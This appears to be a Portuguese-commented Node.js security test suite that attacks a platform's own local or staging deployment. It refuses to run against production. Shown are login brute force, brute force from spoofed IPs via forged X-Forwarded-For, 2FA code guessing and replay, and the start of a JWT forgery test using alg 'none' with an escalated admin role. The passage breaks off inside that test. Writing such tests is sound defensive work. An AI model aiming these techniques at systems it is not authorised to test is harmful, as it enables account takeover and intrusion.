#!/usr/bin/env node
/**
 * Bateria de testes de segurança: ataques reais contra o sistema rodando (API, banco, cache, storage e logs).
 *
 *   Local:   ADMIN_EMAIL=… ADMIN_PASS=… OWNER_EMAIL=… OWNER_PASS=… ATT_EMAIL=… ATT_PASS=… node scripts/security-tests.mjs
 *   Homologação: SEC_ALLOW_REMOTE=homologacao BASE=… SEC_SSH=root@IP (mesmas variáveis) node scripts/security-tests.mjs
 *   Produção:    nunca (recusa rodar). Use scripts/prod-check.mjs, que só lê.
 *
 * ADMIN_TOTP  chave do app autenticador do admin (base32): o painel da plataforma exige 2FA.
 *
 * BASE        endereço do app (padrão http://localhost:8090)
 * SEC_SSH     host para rodar `docker exec` remoto (banco, Redis, storage e logs ficam acessíveis só por dentro)
 * SEC_STATE   estado entre execuções (loja de teste de isolamento). Padrão .local/security-state.json
 * SEC_OUT     pasta do resultado (results.json). Padrão .local/security-report
 * SEC_ISOLATION=0  não cria a loja de teste usada no ataque entre lojas (IDOR)
 *
 * Simula ataques de vários IPs falando direto com a API de dentro da rede do Docker (é o único jeito
 * de testar força bruta distribuída, já que de fora o IP não pode mais ser forjado).
 * Sai com código 1 se algum teste falhar.
 */
import { spawnSync } from 'node:child_process';
import { createHash, createHmac, randomBytes } from 'node:crypto';
import { existsSync, mkdirSync, readFileSync, writeFileSync } from 'node:fs';
import { dirname } from 'node:path';
import net from 'node:net';

const BASE = (process.env.BASE ?? 'http://localhost:8090').replace(/\/$/, '');
const P = process.env.COMPOSE_PROJECT ?? 'armazene-aqui';
const SSH = process.env.SEC_SSH ?? '';
const STATE = process.env.SEC_STATE ?? '.local/security-state.json';
const OUT = process.env.SEC_OUT ?? '.local/security-report';
const ISOLATION = process.env.SEC_ISOLATION !== '0';
const need = (k) => {
  if (!process.env[k]) {
    console.error(`Defina ${k}`);
    process.exit(2);
  }
  return process.env[k];
};
const C = {
  admin: { email: need('ADMIN_EMAIL'), password: need('ADMIN_PASS'), totp: process.env.ADMIN_TOTP },
  owner: { email: need('OWNER_EMAIL'), password: need('OWNER_PASS') },
  att: { email: need('ATT_EMAIL'), password: need('ATT_PASS') },
};
const RUN = Date.now().toString(36);
const HTTPS = BASE.startsWith('https://');
const HOST = new URL(BASE).hostname;
const REMOTE = !['localhost', '127.0.0.1'].includes(HOST);
// A bateria ataca, cria contas e mexe no 2FA de teste: só local ou homologação, nunca em produção.
if (REMOTE && process.env.SEC_ALLOW_REMOTE !== 'homologacao') {
  console.error('Esta bateria só roda em ambiente local ou de homologação (SEC_ALLOW_REMOTE=homologacao).\nPara produção use: node scripts/prod-check.mjs');
  process.exit(2);
}
const sha256 = (s) => createHash('sha256').update(s).digest('hex');
const sleep = (ms) => new Promise((r) => setTimeout(r, ms));

/* ---------------- HTTP ---------------- */

async function http(method, path, { body, headers = {}, token, cookie, raw, form } = {}) {
  const h = { ...headers };
  if (body !== undefined) h['content-type'] = 'application/json';
  if (token) h.authorization = `Bearer ${token}`;
  if (cookie) h.cookie = cookie;
  const res = await fetch(BASE + path, { method, headers: h, body: form ?? raw ?? (body !== undefined ? JSON.stringify(body) : undefined), redirect: 'manual' });
  const text = await res.text();
  let json = null;
  try {
    json = JSON.parse(text);
  } catch {
    /* não é JSON */
  }
  return { status: res.status, headers: res.headers, text, json, setCookie: res.headers.getSetCookie?.() ?? [] };
}

/* TOTP (RFC 6238) para entrar em contas com 2FA, como faria o app autenticador. */
const B32 = 'ABCDEFGHIJKLMNOPQRSTUVWXYZ234567';
function b32(sec) {
  let bits = 0, v = 0;
  const out = [];
  for (const ch of sec.toUpperCase().replace(/[^A-Z2-7]/g, '')) {
    v = (v << 5) | B32.indexOf(ch);
    bits += 5;
    if (bits >= 8) { out.push((v >>> (bits - 8)) & 255); bits -= 8; }
  }
  return Buffer.from(out);
}
const stepNow = () => Math.floor(Date.now() / 30000);
function totpAt(secret, step) {
  const msg = Buffer.alloc(8);
  msg.writeBigUInt64BE(BigInt(step));
  const h = createHmac('sha1', b32(secret)).update(msg).digest();
  const o = h[h.length - 1] & 15;
  return String((((h[o] & 127) << 24) | (h[o + 1] << 16) | (h[o + 2] << 8) | h[o + 3]) % 1e6).padStart(6, '0');
}
/** Código ainda não usado: a API aceita o passo anterior, o atual e o próximo, e cada um só uma vez. */
const lastStep = new Map();
async function freshCode(secret) {
  for (;;) {
    // Longe da virada da janela de 30 s: diferença de relógio entre esta máquina e o servidor não muda o passo.
    const into = (Date.now() / 1000) % 30;
    if (into < 2 || into > 28) {
      await sleep(500);
      continue;
    }
    const now = stepNow();
    const used = lastStep.get(secret) ?? -Infinity;
    const step = [now - 1, now, now + 1].find((x) => x > used);
    if (step !== undefined) {
      lastStep.set(secret, step);
      return totpAt(secret, step);
    }
    await sleep(1000);
  }
}

async function login(cred, headers) {
  let r = await http('POST', '/api/auth/login', { body: { email: cred.email, password: cred.password }, headers });
  if (r.json?.ticket && cred.totp) r = await http('POST', '/api/auth/login/2fa', { body: { ticket: r.json.ticket, code: await freshCode(cred.totp) }, headers });
  const sc = r.setCookie.find((s) => s.startsWith('aq_rt='));
  return { ...r, token: r.json?.accessToken ?? null, cookie: sc ? sc.split(';')[0] : null, rawCookie: sc ?? '', user: r.json?.user ?? null };
}
const refresh = (cookie, xhr = true) => http('POST', '/api/auth/refresh', { cookie, headers: xhr ? { 'x-requested-with': 'aq-web' } : {} }).then((r) => {
  const sc = r.setCookie.find((s) => s.startsWith('aq_rt='));
  return { ...r, token: r.json?.accessToken ?? null, cookie: sc ? sc.split(';')[0] : null };
});

/* ---------------- Acesso por dentro (docker exec, local ou via SSH) ---------------- */

const q = (s) => `'${String(s).replace(/'/g, `'\\''`)}'`;
function dx(svc, script, input) {
  const c = `${P}-${svc}-1`;
  const r = SSH
    ? spawnSync('ssh', ['-o', 'BatchMode=yes', SSH, `docker exec -i ${c} sh -c ${q(script)}`], { encoding: 'utf8', input, maxBuffer: 256 << 20 })
    : spawnSync('docker', ['exec', '-i', c, 'sh', '-c', script], { encoding: 'utf8', input, maxBuffer: 256 << 20 });
  return { code: r.status, out: (r.stdout ?? '').trim(), err: (r.stderr ?? '').trim() };
}
function dlogs(svc, tail = 20000) {
  const c = `${P}-${svc}-1`;
  const r = SSH ? spawnSync('ssh', ['-o', 'BatchMode=yes', SSH, `docker logs --tail ${tail} ${c} 2>&1`], { encoding: 'utf8', maxBuffer: 256 << 20 }) : spawnSync('docker', ['logs', '--tail', String(tail), c], { encoding: 'utf8', maxBuffer: 256 << 20 });
  return (r.stdout ?? '') + (r.stderr ?? '');
}
const psql = (sql, role = 'aq_owner') => dx('postgres', `psql -U ${role} -d armazene -qtAX -v ON_ERROR_STOP=1 -f -`, sql);
const scalar = (sql, role) => {
  const r = psql(sql, role);
  if (r.code !== 0) throw new Error(`SQL falhou (${role ?? 'aq_owner'}): ${r.err.split('\n')[0]}`);
  return r.out;
};
/** Conta quantas vezes cada agulha aparece num dump completo dos dados do banco. */
function dumpHits(needles) {
  const args = needles.filter(Boolean).map((n) => `-e ${q(n)}`).join(' ');
  const r = dx('postgres', `pg_dump -U aq_owner -d armazene --data-only | grep -c -F ${args} || true`);
  return Number(r.out || 0);
}
/** Procura agulhas em todos os valores string do Redis. */
function redisHits(needles) {
  const lua = "local n=0 for _,k in ipairs(redis.call('keys','*')) do if redis.call('type',k).ok=='string' then local v=redis.call('get',k) for i=1,#ARGV do if string.find(v,ARGV[i],1,true) then n=n+1 end end end end return n";
  const r = dx('redis', `redis-cli -a "$REDIS_PASSWORD" --no-auth-warning EVAL "$(cat)" 0 ${needles.filter(Boolean).map(q).join(' ')}`, lua);
  return Number(r.out || 0);
}
function redisDel(patterns) {
  const lua = "local n=0 for i=1,#ARGV do for _,k in ipairs(redis.call('keys',ARGV[i])) do n=n+redis.call('del',k) end end return n";
  return dx('redis', `redis-cli -a "$REDIS_PASSWORD" --no-auth-warning EVAL "$(cat)" 0 ${patterns.map(q).join(' ')}`, lua).out;
}
/** Logins direto na API (sem passar pelo nginx), cada um com o IP informado: simula atacantes distribuídos. */
function innerLogins(attempts) {
  const lines = attempts.map((a) => `${a.ip}\t${JSON.stringify({ email: a.email, password: a.password })}`).join('\n') + '\n';
  const script =
    'T="$(printf \'\\t\')"; while IFS="$T" read -r ip body; do ' +
    's=$(wget -q -S -O /dev/null --header "content-type: application/json" --header "x-forwarded-for: $ip" --post-data "$body" http://api:3333/api/auth/login 2>&1 | grep -o "HTTP/1.1 [0-9]*" | tail -1 | cut -d" " -f2); ' +
    'echo "${s:-000}"; done';
  const r = dx('web', script, lines);
  return r.out.split('\n').filter(Boolean).map(Number);
}
function innerGet(ip, path) {
  const r = dx('web', `wget -q -S -O /dev/null --header "x-forwarded-for: ${ip}" http://api:3333${path} 2>&1 | grep -o "HTTP/1.1 [0-9]*" | tail -1 | cut -d" " -f2`);
  return Number(r.out || 0);
}

/* ---------------- Execução ---------------- */

const results = [];
let cur = null;
const ok = (cond, yes, no) => {
  cur.evidence.push(`${cond ? '✓' : '✗'} ${cond ? yes : (no ?? yes)}`);
  if (!cond) cur.status = 'fail';
  return cond;
};
const note = (msg) => cur.evidence.push(`· ${msg}`);
const warn = (msg) => {
  cur.evidence.push(`! ${msg}`);
  if (cur.status === 'pass') cur.status = 'warn';
};
const SKIP = Symbol('skip');
async function test(group, name, barrier, fn) {
  cur = { group, name, barrier, status: 'pass', evidence: [], ms: 0 };
  const t0 = Date.now();
  try {
    if ((await fn()) === SKIP) cur.status = 'skip';
  } catch (e) {
    cur.status = 'fail';
    cur.evidence.push(`✗ erro no teste: ${String(e.message ?? e).split('\n')[0]}`);
  }
  cur.ms = Date.now() - t0;
  results.push(cur);
  const icon = { pass: '✓', warn: '!', fail: '✗', skip: '-' }[cur.status];
  console.log(`${icon} [${group}] ${name}${cur.status === 'fail' ? `\n    ${cur.evidence.filter((e) => e.startsWith('✗')).join('\n    ')}` : ''}`);
}
const statuses = (arr) => arr.join(' ');

/** Zera e cadastra o 2FA da conta de teste (ambiente descartável), como a pessoa faria ao escanear o QR code. */
async function enroll(cred) {
  scalar(`UPDATE users SET "totpSecret" = NULL, "totpEnabledAt" = NULL, "recoveryCodes" = '{}' WHERE email = '${cred.email.toLowerCase().replace(/'/g, "''")}'`);
  cred.totp = undefined;
  redisDel(['mfa:used:*']); // chave nova: os passos usados com a antiga não contam
  const s = await login(cred);
  const setup = await http('POST', '/api/auth/2fa/setup', { token: s.token });
  const secret = setup.json?.secret;
  if (!secret) throw new Error(`cadastro do 2FA de ${cred.email} falhou: ${setup.status} ${s.status}`);
  const en = await http('POST', '/api/auth/2fa/enable', { token: s.token, body: { code: await freshCode(secret) } });
  if (en.status !== 200) throw new Error(`ativação do 2FA falhou: ${en.status}`);
  cred.totp = secret;
  return en.json;
}
redisDel(['aq-rl:*', 'sec:fail:*', 'mfa:*']);
scalar('DELETE FROM security_blocks'); // ambiente descartável: a reincidência começa do zero
scalar('DELETE FROM security_configs'); // começa do padrão de fábrica (tudo em observação)
await sleep(6000);
await enroll(C.admin);
// Lojas entram só com senha: nenhuma conta de loja fica com 2FA.
scalar(`UPDATE users SET "totpSecret" = NULL, "totpEnabledAt" = NULL, "recoveryCodes" = '{}' WHERE role <> 'PLATFORM_ADMIN'`);

const started = new Date();
const admin = await login(C.admin);
if (!admin.token) {
  console.error('Não foi possível entrar como admin:', admin.status, admin.text.slice(0, 200));
  process.exit(2);
}
const me = await http('GET', '/api/admin/security/overview?days=1', { token: admin.token });
const MYIP = me.json?.me?.ip;
if (!MYIP) {
  console.error('Painel de segurança indisponível:', me.status, me.text.slice(0, 200));
  process.exit(2);
}
const TEST_IPS = ['198.51.100.*', '203.0.113.*'];
const resetMine = () => {
  scalar(`UPDATE security_blocks SET "removedAt" = now(), "removedBy" = 'bateria' WHERE "removedAt" IS NULL AND (target LIKE '198.51.100.%' OR target LIKE '203.0.113.%')`);
  return redisDel([`aq-rl:*${MYIP}*`, 'aq-rl:login*', `sec:fail:ip:${MYIP}`, ...TEST_IPS.map((p) => `sec:fail:ip:${p}`), ...TEST_IPS.map((p) => `aq-rl:*${p}*`)]);
};
resetMine();
console.log(`Alvo: ${BASE} · seu IP visto pela API: ${MYIP} · acesso interno: ${SSH ? `ssh ${SSH}` : 'docker local'}\n`);

/* ======== Cabeçalhos e transporte ======== */

await test('Transporte', 'Cabeçalhos de proteção no navegador', 'CSP, anti-clickjacking, nosniff, referrer e isolamento de janela', async () => {
  const r = await http('GET', '/login');
  const csp = r.headers.get('content-security-policy') ?? '';
  const script = /script-src ([^;]+)/.exec(csp)?.[1] ?? /default-src ([^;]+)/.exec(csp)?.[1] ?? '';
  ok(!!csp, 'Content-Security-Policy presente', 'sem Content-Security-Policy');
  ok(script.includes("'self'") && !script.includes('unsafe-inline') && !script.includes('unsafe-eval'), `scripts só do próprio site (script-src ${script.trim()})`, `script-src permissivo: ${script}`);
  ok(/frame-ancestors 'none'/.test(csp), "frame-ancestors 'none' (não pode ser embutido em outro site)");
  ok(/object-src 'none'/.test(csp), "object-src 'none'");
  ok(r.headers.get('x-content-type-options') === 'nosniff', 'X-Content-Type-Options: nosniff');
  ok(r.headers.get('referrer-policy') === 'no-referrer', 'Referrer-Policy: no-referrer (links não vazam a URL)');
  ok(r.headers.get('cross-origin-opener-policy') === 'same-origin', 'Cross-Origin-Opener-Policy: same-origin');
  ok(/camera=\(self\)/.test(r.headers.get('permissions-policy') ?? ''), 'Permissions-Policy limita câmera ao próprio site');
});

await test('Transporte', 'Servidor não revela tecnologia nem versão', 'server_tokens off, sem X-Powered-By', async () => {
  const r = await http('GET', '/api/health');
  const server = r.headers.get('server') ?? '';
  ok(!r.headers.get('x-powered-by'), 'sem X-Powered-By');
  ok(!/\d/.test(server), `cabeçalho Server sem versão (${server || 'ausente'})`, `Server expõe versão: ${server}`);
  if (REMOTE && !HOST.endsWith('trycloudflare.com')) ok(!server && !r.headers.get('via'), 'sem cabeçalhos Server e Via (o proxy não se identifica)', `proxy se identifica: Server=${server} Via=${r.headers.get('via')}`);
  ok(r.headers.get('x-content-type-options') === 'nosniff', 'API com nosniff');
  const nf = await http('GET', '/api/rota-inexistente-123');
  ok(nf.status === 404 && !/route|fastify|GET:|express|nginx/i.test(nf.text), `rota inexistente: ${nf.status} ${nf.text}`, `404 revela detalhes: ${nf.text.slice(0, 120)}`);
  const bad = await http('POST', '/api/auth/login', { raw: 'x', headers: { 'content-type': 'text/plain' } });
  ok(bad.status >= 400 && bad.status < 500 && !/fastify|FST_|content-type parser|Unsupported Media Type/i.test(bad.text), `formato não suportado: ${bad.status} ${bad.text.slice(0, 80)}`);
});

await test('Transporte', 'Cookie de sessão protegido', 'HttpOnly + SameSite=Strict + Secure + escopo /api/auth', async () => {
  const c = admin.rawCookie;
  ok(/HttpOnly/i.test(c), 'HttpOnly (JavaScript não lê o cookie, nem num XSS)');
  ok(/SameSite=Strict/i.test(c), 'SameSite=Strict (outro site não usa a sessão: CSRF)');
  ok(/Path=\/api\/auth/i.test(c), 'escopo só /api/auth (não viaja nas outras requisições)');
  if (HTTPS) ok(/Secure/i.test(c), 'Secure (só trafega em HTTPS)');
  else note('Endereço local em HTTP: flag Secure conferida só no ambiente HTTPS');
  ok(!/aq_rt=[^;]{0,20};/.test(c), 'token longo e aleatório (≥ 384 bits)');
});

await test('Transporte', 'HTTPS obrigatório', 'HSTS e redirecionamento de HTTP', async () => {
  if (!HTTPS) {
    note('Ambiente local em HTTP: verificado só na VPS');
    return SKIP;
  }
  const r = await http('GET', '/api/health');
  ok(/max-age=\d{7,}/.test(r.headers.get('strict-transport-security') ?? ''), `HSTS: ${r.headers.get('strict-transport-security') ?? 'ausente'}`);
  if (REMOTE && !HOST.endsWith('trycloudflare.com')) {
    const plain = await fetch(`http://${HOST}/`, { redirect: 'manual' }).catch(() => null);
    ok(!!plain && [301, 302, 307, 308].includes(plain.status) && (plain.headers.get('location') ?? '').startsWith('https://'), `http:// redireciona para https:// (${plain?.status ?? 'sem resposta'})`);
  }
});

/* ======== Login e sessão ======== */

const ghost = { email: `naoexiste-${RUN}@example.com`, password: 'SenhaErrada123' };
await test('Login e sessão', 'Resposta igual para e-mail existente e inexistente', 'mensagem única e tempo constante (hash falso para e-mail inexistente)', async () => {
  const tExist = [];
  const tGhost = [];
  let msgs = new Set();
  for (let i = 0; i < 4; i++) {
    let t0 = performance.now();
    const a = await http('POST', '/api/auth/login', { body: { email: C.att.email, password: `errada-${i}-${RUN}` } });
    tExist.push(performance.now() - t0);
    t0 = performance.now();
    const b = await http('POST', '/api/auth/login', { body: ghost });
    tGhost.push(performance.now() - t0);
    msgs.add(`${a.status}:${a.json?.message}`).add(`${b.status}:${b.json?.message}`);
  }
  const med = (a) => a.sort((x, y) => x - y)[Math.floor(a.length / 2)];
  const diff = Math.abs(med(tExist) - med(tGhost));
  ok(msgs.size === 1, `mesma resposta nos dois casos: ${[...msgs][0]}`, `respostas diferentes: ${[...msgs].join(' | ')}`);
  if (diff < 150) ok(true, `diferença de tempo de ${diff.toFixed(0)} ms (mediana): não dá para descobrir quais e-mails existem`);
  else warn(`diferença de tempo de ${diff.toFixed(0)} ms entre e-mail existente e inexistente (rede instável pode influenciar)`);
});

await test('Login e sessão', 'Força bruta numa conta é barrada', 'limite de 8 tentativas a cada 15 min por IP + conta', async () => {
  const s = [];
  for (let i = 0; i < 9; i++) s.push((await http('POST', '/api/auth/login', { body: { email: `forcabruta-${RUN}@example.com`, password: `chute-${i}` } })).status);
  note(`respostas: ${statuses(s)}`);
  ok(s.slice(0, 8).every((x) => x === 401) && s[8] === 429, 'a 9ª tentativa recebeu 429 (bloqueada)', 'a 9ª tentativa não foi bloqueada');
});

await test('Login e sessão', 'X-Forwarded-For forjado não burla o limite', 'IP real vem só do proxy interno (nginx real_ip + TRUST_PROXY=1)', async () => {
  if (!REMOTE) {
    note('acesso direto ao nginx local, sem proxy na frente: o teste vale pelo túnel ou na VPS');
    return SKIP;
  }
  const s = [];
  for (let i = 0; i < 10; i++) {
    const fake = `${1 + (i % 200)}.${(i * 7) % 255}.${(i * 13) % 255}.${10 + i}`;
    s.push((await http('POST', '/api/auth/login', { body: { email: `forjado-${RUN}@example.com`, password: `chute-${i}` }, headers: { 'x-forwarded-for': fake, 'x-real-ip': fake, 'x-client-ip': fake, forwarded: `for=${fake}` } })).status);
  }
  note(`10 tentativas, cada uma com X-Forwarded-For, X-Real-IP, X-Client-IP e Forwarded diferentes: ${statuses(s)}`);
  ok(s.indexOf(429) === 8, 'bloqueada na 9ª tentativa: os cabeçalhos forjados foram ignorados', `bloqueio não veio na 9ª (primeiro 429 na posição ${s.indexOf(429) + 1})`);
});

await test('Login e sessão', 'Erros de uma conta não travam colegas na mesma rede', 'limite por IP + conta (e não só por IP)', async () => {
  const r = await login(C.att);
  ok(r.status === 200, `logo depois dos ataques acima, ${C.att.email} entrou normalmente (200)`, `login legítimo recebeu ${r.status}`);
});
/* ======== Verificação em duas etapas (2FA) ======== */

// As regras do 2FA são testadas num admin descartável (só o admin da plataforma usa 2FA).
C.bot = { email: `mfa-bot-${RUN}@example.com`, password: C.admin.password };
scalar(`INSERT INTO users (id, name, email, "passwordHash", role, "termsVersion", "updatedAt") SELECT gen_random_uuid(), 'Robô 2FA', '${C.bot.email}', "passwordHash", 'PLATFORM_ADMIN', "termsVersion", now() FROM users WHERE email = '${C.admin.email.toLowerCase()}'`);
const attEmail = C.bot.email.toLowerCase();
const attSql = `email = '${attEmail.replace(/'/g, "''")}'`;
const clear2fa = () => scalar(`UPDATE users SET "totpSecret" = NULL, "totpEnabledAt" = NULL, "recoveryCodes" = '{}' WHERE ${attSql}`);
const clearAcct = () => {
  redisDel([`sec:fail:acct:${sha256(attEmail).slice(0, 32)}`]);
  resetMine();
};
const mfa = { secret: null, codes: [] };
clear2fa();
clearAcct();
const password2 = async () => (await http('POST', '/api/auth/login', { body: { email: C.bot.email, password: C.bot.password } })).json?.ticket;
const second = (ticket, code) => http('POST', '/api/auth/login/2fa', { body: { ticket, code } });

await test('Duas etapas', 'Senha certa sem o código do celular não abre sessão', '2FA por app autenticador (TOTP, RFC 6238): a senha sozinha não basta', async () => {
  C.bot.totp = undefined;
  const s = await login(C.bot);
  const gate = await http('GET', '/api/admin/defense', { token: s.token });
  ok(gate.status === 403 && gate.json?.code === 'MFA_REQUIRED', `admin sem 2FA não usa nada do painel até escanear o QR code (${gate.status} ${gate.json?.code ?? ''})`);
  const setup = await http('POST', '/api/auth/2fa/setup', { token: s.token });
  ok(setup.status === 200 && /^[A-Z2-7]{32}$/.test(setup.json?.secret ?? '') && setup.json?.uri?.startsWith('otpauth://totp/'), `ativação gera chave de 160 bits e QR code (${setup.status})`);
  mfa.secret = setup.json?.secret;
  const bad = await http('POST', '/api/auth/2fa/enable', { token: s.token, body: { code: '000000' } });
  ok(bad.status === 400, `ativar com código errado é recusado (${bad.status})`);
  const en = await http('POST', '/api/auth/2fa/enable', { token: s.token, body: { code: await freshCode(mfa.secret) } });
  mfa.codes = en.json?.recoveryCodes ?? [];
  ok(en.status === 200 && mfa.codes.length === 10, `ativado com o código do app; 10 códigos de recuperação entregues uma vez (${en.status})`);
  const old = await refresh(s.cookie);
  ok(old.status === 401, `sessão aberta só com senha antes da ativação é encerrada (${old.status})`);
  const p = await http('POST', '/api/auth/login', { body: { email: C.bot.email, password: C.bot.password } });
  ok(p.status === 200 && p.json?.mfaRequired === true && !!p.json?.ticket, 'login com a senha certa devolve só um pedido de código');
  ok(!p.json?.accessToken && !p.setCookie.some((c) => c.startsWith('aq_rt=')), 'nenhum token nem cookie de sessão antes do código', 'senha sozinha abriu sessão');
});

await test('Duas etapas', 'Chutar o código de 6 dígitos não funciona', 'máximo de 5 códigos por senha digitada; erros contam para a trava da conta', async () => {
  if (!mfa.secret) return SKIP;
  const t = await password2();
  const codes = [];
  for (let i = 0; i < 5; i++) codes.push((await second(t, String(100000 + i))).status);
  ok(codes.every((c) => c === 401), `5 códigos errados recusados (${statuses(codes)})`);
  const after = await second(t, await freshCode(mfa.secret));
  ok(after.status === 401, `depois de 5 erros nem o código certo vale: precisa digitar a senha de novo (${after.status})`);
  const fake = await second('x'.repeat(43), '123456');
  ok(fake.status === 401, `verificação inventada é recusada (${fake.status})`);
  ok(Number(scalar(`SELECT count(*) FROM audit_logs WHERE action = 'auth.mfa_failed' AND "createdAt" > now() - interval '5 minutes'`)) >= 5, 'cada erro fica na trilha de auditoria (painel de segurança)');
  clearAcct();
});

await test('Duas etapas', 'Código já usado não serve de novo', 'cada código vale uma vez (anti-replay) e a verificação expira em 5 min', async () => {
  if (!mfa.secret) return SKIP;
  const code = await freshCode(mfa.secret);
  const a = await second(await password2(), code);
  ok(a.status === 200 && !!a.json?.accessToken && a.json?.user?.mfa === true, `código certo abre a sessão marcada com 2FA (${a.status})`);
  const b = await second(await password2(), code);
  ok(b.status === 401, `o mesmo código numa segunda tentativa é recusado (${b.status})`, `código reaproveitado entrou (${b.status})`);
  const t = await password2();
  const used = await second(t, await freshCode(mfa.secret));
  const again = await second(t, '123456');
  ok(used.status === 200 && again.status === 401, `cada pedido de código abre uma sessão só (${used.status}, ${again.status})`);
  clearAcct();
});

await test('Duas etapas', 'Código de recuperação vale uma única vez', 'códigos guardados só como HMAC; uso apagado no banco de forma atômica', async () => {
  if (!mfa.codes.length) return SKIP;
  const rc = mfa.codes[0];
  const a = await second(await password2(), rc.toLowerCase());
  ok(a.status === 200, `código de recuperação entra (${a.status})`);
  const b = await second(await password2(), rc);
  ok(b.status === 401, `o mesmo código de recuperação não entra de novo (${b.status})`);
  const st = await http('GET', '/api/auth/2fa', { token: a.json?.accessToken });
  ok(st.json?.recoveryLeft === 9, `restam 9 códigos (${st.json?.recoveryLeft})`);
  clearAcct();
});

await test('Criptografia', 'Chave do 2FA e códigos de recuperação não ficam em claro', 'chave TOTP com AES-256-GCM presa ao usuário; códigos de recuperação com HMAC-SHA256', async () => {
  if (!mfa.secret) return SKIP;
  const col = scalar(`SELECT "totpSecret" FROM users WHERE ${attSql}`);
  ok(/^[\w-]+\.[\w-]{16}\.[\w-]{22}\.[\w-]+$/.test(col), `coluna no formato cifrado (versão.IV.tag.cifra): ${col.slice(0, 12)}…`);
  const rc = mfa.codes[1];
  const hits = dumpHits([mfa.secret, rc, rc.replace('-', ''), sha256(rc), sha256(rc.replace('-', ''))]);
  ok(hits === 0, 'dump completo do banco não contém a chave nem os códigos (nem SHA-256 simples)', `${hits} ocorrência(s) no dump`);
  ok(redisHits([mfa.secret]) === 0, 'cache não contém a chave');
  ok(!dlogs('api').includes(mfa.secret) && !dlogs('api').includes(rc), 'logs não contêm a chave nem os códigos');
});

await test('Duas etapas', 'Painel da plataforma exige 2FA', 'admin sem 2FA não usa o painel mesmo com a senha certa (checado na API)', async () => {
  const adminSql = `email = '${C.admin.email.toLowerCase().replace(/'/g, "''")}'`;
  const saved = scalar(`SELECT coalesce("totpEnabledAt"::text, '') FROM users WHERE ${adminSql}`);
  if (!saved) {
    warn('o admin ainda não ativou o 2FA: ative em Segurança da conta');
    return;
  }
  ok(admin.user?.mfa === true, 'a sessão do admin usada nesta bateria foi aberta com 2FA');
  scalar(`UPDATE users SET "totpEnabledAt" = NULL WHERE ${adminSql}`);
  try {
    const s = await http('POST', '/api/auth/login', { body: { email: C.admin.email, password: C.admin.password } });
    const r = await http('GET', '/api/admin/security/overview?days=1', { token: s.json?.accessToken });
    ok(r.status === 403 && r.json?.code === 'MFA_REQUIRED', `admin entrando só com senha recebe 403 MFA_REQUIRED no painel (${r.status})`);
    if (s.json?.accessToken) await http('POST', '/api/auth/logout', { cookie: (s.setCookie.find((c) => c.startsWith('aq_rt=')) ?? '').split(';')[0] });
  } finally {
    scalar(`UPDATE users SET "totpEnabledAt" = '${saved}' WHERE ${adminSql}`);
  }
  const off = await http('POST', '/api/auth/2fa/disable', { token: admin.token, body: { password: 'x', code: '000000' } });
  ok(off.status === 403, `admin não consegue desligar o próprio 2FA (${off.status})`);
});

await test('Duas etapas', 'Admin não consegue desligar o 2FA obrigatório', 'obrigatório por perfil, definido no painel e checado na API', async () => {
  if (!mfa.codes.length) return SKIP;
  const s = await second(await password2(), await freshCode(mfa.secret));
  const off = await http('POST', '/api/auth/2fa/disable', { token: s.json?.accessToken, body: { password: C.bot.password, code: mfa.codes[2] } });
  ok(off.status === 403, `desligar é recusado mesmo com senha e código certos (${off.status})`);
});
await test('Duas etapas', 'Lojista entra só com a senha', '2FA desligado para as lojas pela plataforma (Defesas); a API não deixa ativar', async () => {
  const r = await login(C.att);
  ok(r.status === 200 && !!r.token && !r.json?.ticket, `login do lojista abre a sessão direto, sem pedir código (${r.status})`);
  ok(r.user?.mfaRequired === false, 'a tela de QR code não é exigida');
  const use = await http('GET', '/api/purchases', { token: r.token });
  ok(use.status === 200, `lojista usa o painel normalmente (${use.status})`);
  const setup = await http('POST', '/api/auth/2fa/setup', { token: r.token });
  ok(setup.status === 403, `ativar 2FA numa conta de loja é recusado (${setup.status})`);
});
clearAcct();
scalar(`DELETE FROM users WHERE ${attSql}`);
resetMine();

await test('Login e sessão', 'Ataque distribuído (muitos IPs) trava a conta', `conta trava após 10 erros seguidos, de qualquer IP, por 15 min`, async () => {
  const email = `distribuido-${RUN}@example.com`;
  const s = innerLogins(Array.from({ length: 11 }, (_, i) => ({ ip: `203.0.113.${10 + i}`, email, password: `chute-${i}` })));
  note(`11 tentativas, cada uma de um IP diferente (203.0.113.10 a .20): ${statuses(s)}`);
  ok(s.length === 11 && s.slice(0, 10).every((x) => x === 401) && s[10] === 429, 'a 11ª tentativa foi recusada com a conta travada', 'a conta não travou');
  const audited = Number(scalar(`SELECT count(*) FROM audit_logs WHERE action = 'auth.account_locked' AND meta->>'email' = 'di***@example.com' AND "createdAt" > now() - interval '5 minutes'`));
  ok(audited >= 1, 'evento "Conta travada" registrado na auditoria (aparece no painel)');
});

await test('Login e sessão', 'IP com força bruta é bloqueado automaticamente', 'bloqueio automático após 30 erros em 1 h, valendo para todo o sistema', async () => {
  const ip = '198.51.100.77';
  const s = innerLogins(Array.from({ length: 30 }, (_, i) => ({ ip, email: `auto-${i}-${RUN}@example.com`, password: 'chute' })));
  note(`30 logins errados de ${ip} com 30 e-mails diferentes: ${s.filter((x) => x === 401).length} × 401`);
  const after = innerGet(ip, '/api/catalog/models');
  ok(after === 403, `depois disso, qualquer requisição de ${ip} recebe 403 (bloqueado)`, `requisição do IP atacante recebeu ${after}`);
  const mine = await http('GET', '/api/auth/me', { token: admin.token });
  ok(mine.status === 200, 'os demais usuários continuam acessando normalmente');
  const ov = await http('GET', '/api/admin/security/overview?days=1', { token: admin.token });
  const listed = ov.json?.blocked?.find((b) => b.ip === ip);
  ok(!!listed && listed.auto, 'o IP aparece em "IPs bloqueados" no painel, marcado como automático');
  const un = await http('DELETE', `/api/admin/security/blocked-ips/${ip}`, { token: admin.token });
  ok(un.status === 200 && innerGet(ip, '/api/catalog/models') === 401, 'desbloqueio pelo painel funciona (o IP volta a receber 401 em vez de 403)');
});

let attSession = await login(C.att);
await test('Login e sessão', 'Token de acesso adulterado é recusado', 'JWT HS256 com emissor e público fixos; algoritmo "none" proibido', async () => {
  const [h, p] = attSession.token.split('.');
  const b64 = (o) => Buffer.from(JSON.stringify(o)).toString('base64url');
  const payload = JSON.parse(Buffer.from(p, 'base64url').toString());
  const sign = (hh, pp, key) => `${hh}.${pp}.${createHmac('sha256', key).update(`${hh}.${pp}`).digest('base64url')}`;
  const forged = {
    'algoritmo "none"': `${b64({ alg: 'none', typ: 'JWT' })}.${b64({ ...payload, role: 'PLATFORM_ADMIN' })}.`,
